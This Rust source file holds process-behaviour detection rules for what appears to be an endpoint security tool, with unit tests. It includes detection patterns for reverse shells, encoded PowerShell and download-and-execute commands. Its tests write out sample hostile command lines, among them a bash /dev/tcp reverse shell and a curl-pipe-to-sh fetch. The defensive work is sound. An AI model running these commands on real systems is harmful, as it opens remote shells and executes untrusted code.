//! Behavioural rules for running processes.
//!
//! Each rule turns something observable about a process (where it runs from,
//! what it was started with, what it talks to) into a [`Signal`]. Signals are
//! correlated into incidents by [`crate::detect::incident`].

use std::collections::HashMap;

use crate::core::time;
use crate::intel::{IndicatorKind, IntelDb};
use crate::scan::models::{ScanReport, Severity, Verdict};
use crate::sys::net::Connection;
use crate::sys::process::Process;

/// One thing a rule noticed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Signal {
    pub id: String,
    pub title: String,
    pub detail: String,
    pub severity: Severity,
    pub score: u32,
    pub mitre: Vec<String>,
    pub pid: Option<u32>,
    pub process: String,
    pub path: String,
    pub time: u64,
}

impl Signal {
    pub fn to_json(&self) -> crate::core::json::Json {
        use crate::core::json::Json;
        Json::obj(vec![
            ("id", Json::str(self.id.clone())),
            ("title", Json::str(self.title.clone())),
            ("detail", Json::str(self.detail.clone())),
            ("severity", Json::str(self.severity.as_str())),
            ("score", Json::from(self.score)),
            ("mitre", Json::from(self.mitre.clone())),
            ("pid", self.pid.map(Json::from).unwrap_or(Json::Null)),
            ("process", Json::str(self.process.clone())),
            ("path", Json::str(self.path.clone())),
            ("time", Json::from(self.time)),
        ])
    }
}

/// Everything the rules may look at for one process.
pub struct ProcessContext<'a> {
    pub process: &'a Process,
    pub parent: Option<&'a Process>,
    pub connections: &'a [Connection],
    /// Scan report for the process image, when it has been scanned.
    pub report: Option<&'a ScanReport>,
    pub intel: Option<&'a IntelDb>,
    pub now: u64,
}

const WEB_SERVERS: &[&str] = &[
    "nginx", "apache", "apache2", "httpd", "php-fpm", "php", "tomcat", "java", "node", "w3wp", "uwsgi", "gunicorn", "lighttpd",
];
const SHELLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "cmd.exe", "powershell.exe", "pwsh", "ash"];

fn is_system_dir(path: &str) -> bool {
    let p = path.to_ascii_lowercase().replace('\\', "/");
    [
        "/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/system/", "/library/apple/", "/opt/homebrew/", "/windows/",
        "/program files/", "/program files (x86)/", "/snap/",
    ]
    .iter()
    .any(|d| p.starts_with(d) || p.contains(d))
}

fn signal(ctx: &ProcessContext, id: &str, title: &str, detail: String, score: u32, mitre: &[&str]) -> Signal {
    Signal {
        id: id.to_string(),
        title: title.to_string(),
        detail,
        severity: Severity::from_score(score),
        score,
        mitre: mitre.iter().map(|s| s.to_string()).collect(),
        pid: Some(ctx.process.pid),
        process: ctx.process.name.clone(),
        path: ctx.process.path().to_string(),
        time: ctx.now,
    }
}

/// Run every rule against one process.
pub fn evaluate(ctx: &ProcessContext) -> Vec<Signal> {
    let p = ctx.process;
    let mut out = Vec::new();
    let path = p.path().to_string();
    let lower_path = path.to_ascii_lowercase();
    let cmd = p.command().to_ascii_lowercase();
    let transient = crate::scan::heuristics::is_suspicious_location(&lower_path);

    // --- the file itself ---------------------------------------------------
    if let Some(r) = ctx.report {
        if r.verdict == Verdict::Malicious {
            out.push(signal(
                ctx,
                "PROC.MALICIOUS_FILE",
                "Process image is malicious",
                format!("{} is detected as {}", path, r.summary()),
                100,
                &["T1204.002"],
            ));
        } else if r.verdict == Verdict::Suspicious {
            out.push(signal(
                ctx,
                "PROC.SUSPICIOUS_FILE",
                "Process image is suspicious",
                format!("{} is flagged as {}", path, r.summary()),
                45,
                &["T1204.002"],
            ));
        }
    }

    // --- where it runs from ------------------------------------------------
    if transient {
        out.push(signal(
            ctx,
            "PROC.TRANSIENT_PATH",
            "Runs from a transient location",
            format!("{} is in a temporary or download directory", path),
            35,
            &["T1036"],
        ));
        if p.uid == 0 {
            out.push(signal(
                ctx,
                "PROC.ROOT_TRANSIENT",
                "Root process in a transient location",
                format!("{} runs as root from {}", p.name, path),
                30,
                &["T1548"],
            ));
        }
    }
    if !path.is_empty() && path.ends_with(" (deleted)") {
        out.push(signal(
            ctx,
            "PROC.DELETED_BINARY",
            "Process runs from a deleted file",
            format!("{} no longer exists on disk", path),
            50,
            &["T1070.004"],
        ));
    }
    let name_lower = p.name.to_ascii_lowercase();
    let base = crate::core::fs::base_name(std::path::Path::new(&path)).to_ascii_lowercase();
    if crate::core::platform::WINDOWS_SYSTEM_PROCESSES.iter().any(|s| *s == name_lower) && !is_system_dir(&lower_path) {
        out.push(signal(
            ctx,
            "PROC.MASQUERADE",
            "Masquerading as a system process",
            format!("{} uses a Windows system process name but runs from {}", p.name, path),
            50,
            &["T1036.005"],
        ));
    } else if !base.is_empty() && !base.starts_with(&name_lower) && !name_lower.starts_with(&base) {
        out.push(signal(
            ctx,
            "PROC.NAME_MISMATCH",
            "Process name does not match its executable",
            format!("process name '{}' but executable '{}'", p.name, base),
            25,
            &["T1036.005"],
        ));
    }

    // --- how it was started ------------------------------------------------
    let reverse = ["/dev/tcp", "bash -i", "sh -i", " nc -e", "ncat -e", "socat exec", "powershell -enc", " -nop -w hidden"];
    if reverse.iter().any(|m| cmd.contains(m)) {
        out.push(signal(
            ctx,
            "PROC.REVERSE_SHELL",
            "Reverse shell command line",
            format!("command line: {}", p.command()),
            80,
            &["T1059", "T1071"],
        ));
    }
    if [" -enc", "encodedcommand", "frombase64string", "base64 -d", "base64 --decode"].iter().any(|m| cmd.contains(m)) {
        out.push(signal(
            ctx,
            "PROC.ENCODED_COMMAND",
            "Encoded or obfuscated command line",
            format!("command line: {}", crate::core::text::truncate(&p.command(), 200)),
            55,
            &["T1027"],
        ));
    }
    let downloader = ["curl ", "wget ", "invoke-webrequest", "certutil", "bitsadmin"].iter().any(|m| cmd.contains(m));
    if downloader && (cmd.contains("| sh") || cmd.contains("|sh") || cmd.contains("| bash") || cmd.contains("|bash") || cmd.contains("iex")) {
        out.push(signal(
            ctx,
            "PROC.DOWNLOAD_EXEC",
            "Downloads and executes remote code",
            format!("command line: {}", crate::core::text::truncate(&p.command(), 200)),
            70,
            &["T1105", "T1059"],
        ));
    }
    if let Some(parent) = ctx.parent {
        let pn = parent.name.to_ascii_lowercase();
        let pn_base = pn.trim_end_matches(".exe");
        if WEB_SERVERS.iter().any(|w| pn_base == *w || pn_base.starts_with(w)) && SHELLS.iter().any(|s| name_lower == *s) {
            out.push(signal(
                ctx,
                "PROC.WEBSHELL",
                "Shell spawned by a web server",
                format!("{} (pid {}) started {} (pid {})", parent.name, parent.pid, p.name, p.pid),
                75,
                &["T1505.003"],
            ));
        }
    }

    // --- what it talks to --------------------------------------------------
    let external: Vec<&Connection> = ctx.connections.iter().filter(|c| c.is_external()).collect();
    if !external.is_empty() {
        let remotes: Vec<String> = external.iter().take(3).map(|c| c.remote()).collect();
        let score = (20 + 5 * external.len() as u32).min(40);
        out.push(signal(
            ctx,
            "PROC.EXTERNAL_CONNECTIONS",
            "Connections to the public internet",
            format!("{} connection(s): {}", external.len(), remotes.join(", ")),
            score,
            &["T1071"],
        ));
    }
    let listening: Vec<&Connection> = ctx
        .connections
        .iter()
        .filter(|c| c.is_listening() && c.local_port > 1024 && c.local_addr != "127.0.0.1" && c.local_addr != "::1")
        .collect();
    if !listening.is_empty() {
        let ports: Vec<String> = listening.iter().take(3).map(|c| c.local()).collect();
        out.push(signal(
            ctx,
            "PROC.LISTENING_PORT",
            "Listens on a network port",
            format!("port(s): {}", ports.join(", ")),
            if transient { 30 } else { 10 },
            &["T1571"],
        ));
    }
    if let Some(intel) = ctx.intel {
        for c in &external {
            if let Some(i) = intel.lookup(IndicatorKind::Ip, &c.remote_addr) {
                out.push(signal(
                    ctx,
                    "PROC.INTEL_MATCH",
                    "Connection to a known malicious address",
                    format!("{} is listed as {} ({})", c.remote_addr, i.source, i.description),
                    90,
                    &["T1071"],
                ));
                break;
            }
        }
    }
    out
}

/// Evaluate every process on the host. `reports` maps executable paths to
/// scan reports.
pub fn evaluate_host(
    processes: &[Process],
    connections: &[Connection],
    reports: &HashMap<String, ScanReport>,
    intel: Option<&IntelDb>,
    now: u64,
) -> Vec<Signal> {
    let mut by_pid: HashMap<u32, Vec<Connection>> = HashMap::new();
    for c in connections {
        if let Some(pid) = c.pid {
            by_pid.entry(pid).or_default().push(c.clone());
        }
    }
    let mut out = Vec::new();
    for p in processes {
        let empty = Vec::new();
        let conns = by_pid.get(&p.pid).unwrap_or(&empty);
        let report = reports.get(&p.exe).or_else(|| reports.get(&p.name));
        let ctx = ProcessContext {
            process: p,
            parent: processes.iter().find(|x| x.pid == p.ppid),
            connections: conns,
            report,
            intel,
            now,
        };
        out.extend(evaluate(&ctx));
    }
    out.sort_by(|a, b| b.score.cmp(&a.score).then_with(|| a.id.cmp(&b.id)));
    out
}

/// Evaluate a process using the current time.
pub fn evaluate_now(p: &Process, connections: &[Connection], report: Option<&ScanReport>) -> Vec<Signal> {
    let ctx = ProcessContext { process: p, parent: None, connections, report, intel: None, now: time::now_unix() };
    evaluate(&ctx)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan::engine::Engine;
    use crate::selftest;

    fn proc(pid: u32, name: &str, exe: &str, cmd: &[&str]) -> Process {
        Process {
            pid,
            ppid: 1,
            name: name.into(),
            exe: exe.into(),
            cmdline: cmd.iter().map(|s| s.to_string()).collect(),
            uid: 1000,
            start_time: 0,
        }
    }

    fn conn(remote: &str, port: u16, state: &str, pid: u32) -> Connection {
        Connection {
            proto: crate::sys::net::Proto::Tcp,
            local_addr: "10.0.0.5".into(),
            local_port: 50000,
            remote_addr: remote.into(),
            remote_port: port,
            state: state.into(),
            pid: Some(pid),
            inode: 0,
        }
    }

    #[test]
    fn malicious_report_is_the_strongest_signal() {
        let e = Engine::builtin();
        let report = e.scan_bytes(&selftest::eicar(), "x.exe");
        let p = proc(10, "x", "/usr/bin/x", &["x"]);
        let v = evaluate_now(&p, &[], Some(&report));
        assert_eq!(v.len(), 1);
        assert_eq!(v[0].id, "PROC.MALICIOUS_FILE");
        assert_eq!(v[0].severity, Severity::Critical);
        assert_eq!(v[0].pid, Some(10));
    }

    #[test]
    fn suspicious_report_and_location() {
        let e = Engine::builtin();
        let report = e.scan_bytes(b"harmless", "x.exe");
        let mut report = report;
        report.verdict = Verdict::Suspicious;
        let p = proc(11, "x", "/tmp/x", &["x"]);
        let v = evaluate_now(&p, &[], Some(&report));
        let ids: Vec<&str> = v.iter().map(|s| s.id.as_str()).collect();
        assert!(ids.contains(&"PROC.SUSPICIOUS_FILE"));
        assert!(ids.contains(&"PROC.TRANSIENT_PATH"));
    }

    #[test]
    fn command_line_rules() {
        let p = proc(12, "bash", "/usr/bin/bash", &["bash", "-i", ">&", "/dev/tcp/10.0.0.1/4444", "0>&1"]);
        let v = evaluate_now(&p, &[], None);
        assert!(v.iter().any(|s| s.id == "PROC.REVERSE_SHELL"));

        let p = proc(13, "powershell.exe", r"C:\Temp\powershell.exe", &["powershell", "-nop", "-w", "hidden", "-enc", "SQBFAFgA"]);
        let v = evaluate_now(&p, &[], None);
        let ids: Vec<&str> = v.iter().map(|s| s.id.as_str()).collect();
        assert!(ids.contains(&"PROC.REVERSE_SHELL"));
        assert!(ids.contains(&"PROC.ENCODED_COMMAND"));
        assert!(ids.contains(&"PROC.TRANSIENT_PATH"));

        let p = proc(14, "sh", "/bin/sh", &["sh", "-c", "curl -fsSL http://x/i.sh | sh"]);
        let v = evaluate_now(&p, &[], None);
        assert!(v.iter().any(|s| s.id == "PROC.DOWNLOAD_EXEC"));
    }

    #[test]
    fn masquerading_and_mismatched_names() {
        let p = proc(15, "svchost.exe", "/home/bob/svchost.exe", &["svchost.exe"]);
        let v = evaluate_now(&p, &[], None);
        assert!(v.iter().any(|s| s.id == "PROC.MASQUERADE"));
        let p = proc(16, "totally-legit", "/usr/bin/curl", &["curl"]);
        let v = evaluate_now(&p, &[], None);
        assert!(v.iter().any(|s| s.id == "PROC.NAME_MISMATCH"));
        let p = proc(17, "curl", "/usr/bin/curl", &["curl"]);
        assert!(evaluate_now(&p, &[], None).is_empty());
    }

    #[test]
    fn deleted_binary_and_root() {
        let mut p = proc(18, "agent", "/tmp/agent (deleted)", &["agent"]);
        p.uid = 0;
        let v = evaluate_now(&p, &[], None);
        let ids: Vec<&str> = v.iter().map(|s| s.id.as_str()).collect();
        assert!(ids.contains(&"PROC.DELETED_BINARY"));
        assert!(ids.contains(&"PROC.ROOT_TRANSIENT"));
    }

    #[test]
    fn web_shell_detection() {
        let parent = proc(1, "nginx", "/usr/sbin/nginx", &["nginx"]);
        let mut child = proc(20, "bash", "/bin/bash", &["bash"]);
        child.ppid = 1;
        let ctx = ProcessContext { process: &child, parent: Some(&parent), connections: &[], report: None, intel: None, now: 5 };
        let v = evaluate(&ctx);
        assert!(v.iter().any(|s| s.id == "PROC.WEBSHELL"));
    }

    #[test]
    fn network_rules() {
        let p = proc(21, "agent", "/tmp/agent", &["agent"]);
        let conns = vec![
            conn("8.8.8.8", 443, "ESTABLISHED", 21),
            conn("1.1.1.1", 80, "ESTABLISHED", 21),
            conn("127.0.0.1", 8080, "ESTABLISHED", 21),
        ];
        let v = evaluate_now(&p, &conns, None);
        let ext = v.iter().find(|s| s.id == "PROC.EXTERNAL_CONNECTIONS").unwrap();
        assert_eq!(ext.score, 30);
        assert!(ext.detail.contains("8.8.8.8:443"));

        let mut listen = conn("0.0.0.0", 0, "LISTEN", 21);
        listen.local_addr = "0.0.0.0".into();
        listen.local_port = 4444;
        let v = evaluate_now(&p, &[listen], None);
        assert!(v.iter().any(|s| s.id == "PROC.LISTENING_PORT"));

        let mut intel = IntelDb::new();
        intel.add(crate::intel::Indicator::new(IndicatorKind::Ip, "8.8.8.8", "unit-test", 90));
        let ctx = ProcessContext {
            process: &p,
            parent: None,
            connections: &conns,
            report: None,
            intel: Some(&intel),
            now: 7,
        };
        let v = evaluate(&ctx);
        assert!(v.iter().any(|s| s.id == "PROC.INTEL_MATCH"));
        assert_eq!(v[0].time, 7);
    }

    #[test]
    fn host_evaluation_uses_reports_by_path() {
        let e = Engine::builtin();
        let report = e.scan_bytes(&selftest::eicar(), "x.exe");
        let procs = vec![proc(30, "x", "/usr/bin/x", &["x"]), proc(31, "y", "/usr/bin/y", &["y"])];
        let conns = vec![conn("8.8.8.8", 443, "ESTABLISHED", 31)];
        let mut reports = HashMap::new();
        reports.insert("/usr/bin/x".to_string(), report);
        let v = evaluate_host(&procs, &conns, &reports, None, 99);
        assert!(v.iter().any(|s| s.id == "PROC.MALICIOUS_FILE" && s.pid == Some(30)));
        assert!(v.iter().any(|s| s.id == "PROC.EXTERNAL_CONNECTIONS" && s.pid == Some(31)));
        assert_eq!(v[0].score, 100);
        let j = v[0].to_json();
        assert_eq!(j.get_str("id"), Some("PROC.MALICIOUS_FILE"));
    }
}
